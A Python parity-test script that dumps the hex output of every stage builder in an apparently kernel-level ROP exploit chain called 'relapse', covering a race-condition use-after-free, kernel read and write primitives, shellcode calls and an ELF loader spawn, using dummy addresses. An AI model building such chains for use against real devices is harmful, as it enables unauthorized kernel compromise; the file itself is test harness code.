#!/usr/bin/env python3
"""Reference dumper for the relapse ROP stages: emit the SAME
"<fw> <stage> <hex>" lines as dump_stages.c, but produced by the original
Python RelapseOrchestrator stage builders. parity_stages.py diffs the two.

    python host_test/ref_stages.py <fw> [<fw> ...]
"""
import builtins
import os
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

# Silence the stages' diagnostic prints so only our lines reach stdout.
_real_print = builtins.print
builtins.print = lambda *a, **k: None

import rop as rop_mod
import exploit
from offsets import KERNEL
from chains.relapse import RelapseOrchestrator

N = 0x801000000
LC = 0x810000000
LK = 0x820000000
KB = 0xFFFFFFFF80000000


def emit(fw, name, data):
    _real_print(f'{fw} {name} {data.hex()}')


def dump_fw(fw):
    rop_mod.set_firmware(fw)
    exploit._load_exploit_offsets(fw)
    o = RelapseOrchestrator(conn=None, N=N, LC=LC, LK_base=LK,
                            kernel_base=KB, fw=fw, ko=KERNEL.get(fw))
    S = o.SCRATCH

    ids3 = bytes([1,0,0,0, 2,0,0,0, 3,0,0,0])
    grp2 = bytes([0x11,0,0,0, 0x22,0,0,0])

    emit(fw, 'relocate_workarea', o.stage_relocate_workarea(0x20000))
    emit(fw, 'copy_conn_fd',      o.stage_copy_conn_fd(S + 0x40))
    emit(fw, 'aio_cleanup',       o.stage_aio_cleanup(ids3, 3))
    emit(fw, 'close_fds',         o.stage_close_fds([4, 5, 6]))
    emit(fw, 'get_affinity',      o.stage_get_affinity())
    emit(fw, 'park_workers_0',    o.stage_park_workers(0, 4))
    emit(fw, 'park_workers_1',    o.stage_park_workers(1, 4))
    emit(fw, 'setup_batch_0',     o.stage_setup_batch(0, 4))
    emit(fw, 'setup_batch_1',     o.stage_setup_batch(1, 4))
    emit(fw, 'race_load',         o.stage_race_load(grp2, 2, 0x1000, 0x2000))
    emit(fw, 'race_fire_full',    o.stage_race_fire(2, uaf_only=False))
    emit(fw, 'race_fire_uaf',     o.stage_race_fire(2, uaf_only=True))
    emit(fw, 'name_to_mib',       o.stage_name_to_mib('kern.smp.cpus'))
    emit(fw, 'write_test',        o.stage_write_test('kern.smp.cpus', 0x41414141))
    emit(fw, 'cancel_read',       o.stage_cancel_read(grp2, 1, 'kern.smp.cpus'))
    emit(fw, 'cancel_and_test',   o.stage_cancel_and_test(grp2, 1, 'kern.smp.cpus', 0x41414141))
    emit(fw, 'kread_batch',       o.stage_kread_batch([KB + 0x100, KB + 0x108]))
    emit(fw, 'kwrite32',          o.stage_kwrite32(KB + 0x100, 0xDEADBEEF))
    emit(fw, 'kwrite32_batch',    o.stage_kwrite32_batch([(KB + 0x100, 1), (KB + 0x108, 2)]))
    emit(fw, 'kwrite32_oidc',     o.stage_kwrite32_oidc(0x1234))
    emit(fw, 'jitshm_create',     o.stage_jitshm_create(0x4000))
    emit(fw, 'mmap_fd',           o.stage_mmap_fd(0x4000, 5, prot=7, flags=1))
    emit(fw, 'recv_into',         o.stage_recv_into(S + 0x5000, 0x1000))
    emit(fw, 'socket_ipv6_pair',  o.stage_socket_ipv6_pair())
    emit(fw, 'setsockopt_ipv6',   o.stage_setsockopt_ipv6(5, 6))
    emit(fw, 'create_single_pipe', o.stage_create_single_pipe())
    emit(fw, 'call_elfldr',
         o.stage_call_elfldr(KB + 0x5000, rw0=4, rw1=5, rwpipe0=6, rwpipe1=7,
                             pipe_f_data=0xAAAA, kernel_data_base=0xBBBB, dlsym_addr=0))
    emit(fw, 'call_shellcode',
         o.stage_call_shellcode(S + 0x6000, S + 0x7000,
                                result_offset=0x30, result_size=0x30, stack_top=0))
    emit(fw, 'kexp_spawn',
         o.stage_kexp_spawn(KB + 0x5000, master_rd=4, master_wr=5,
                            victim_rd=6, victim_wr=7, allproc_addr=KB + 0x9000,
                            elfldr_addr=S + 0x8000, elfldr_size=0x1000))
    emit(fw, 'kexp_join',         o.stage_kexp_join(0x1234))
    emit(fw, 'done_exit',         o.stage_done(msg='RELAPSE DONE', halt=False))
    emit(fw, 'done_halt',         o.stage_done(msg='RELAPSE DONE', halt=True))
    emit(fw, 'diag_ping',         o.stage_diag('ping'))
    emit(fw, 'diag_socketpair',   o.stage_diag('socketpair'))
    emit(fw, 'diag_aio_submit',   o.stage_diag('aio_submit'))
    emit(fw, 'diag_aio_poll',     o.stage_diag('aio_poll'))
    emit(fw, 'diag_setup_mini',   o.stage_diag('setup_mini'))
    emit(fw, 'diag_getpid',       o.stage_diag('getpid'))


if __name__ == '__main__':
    for fw in sys.argv[1:]:
        dump_fw(fw)
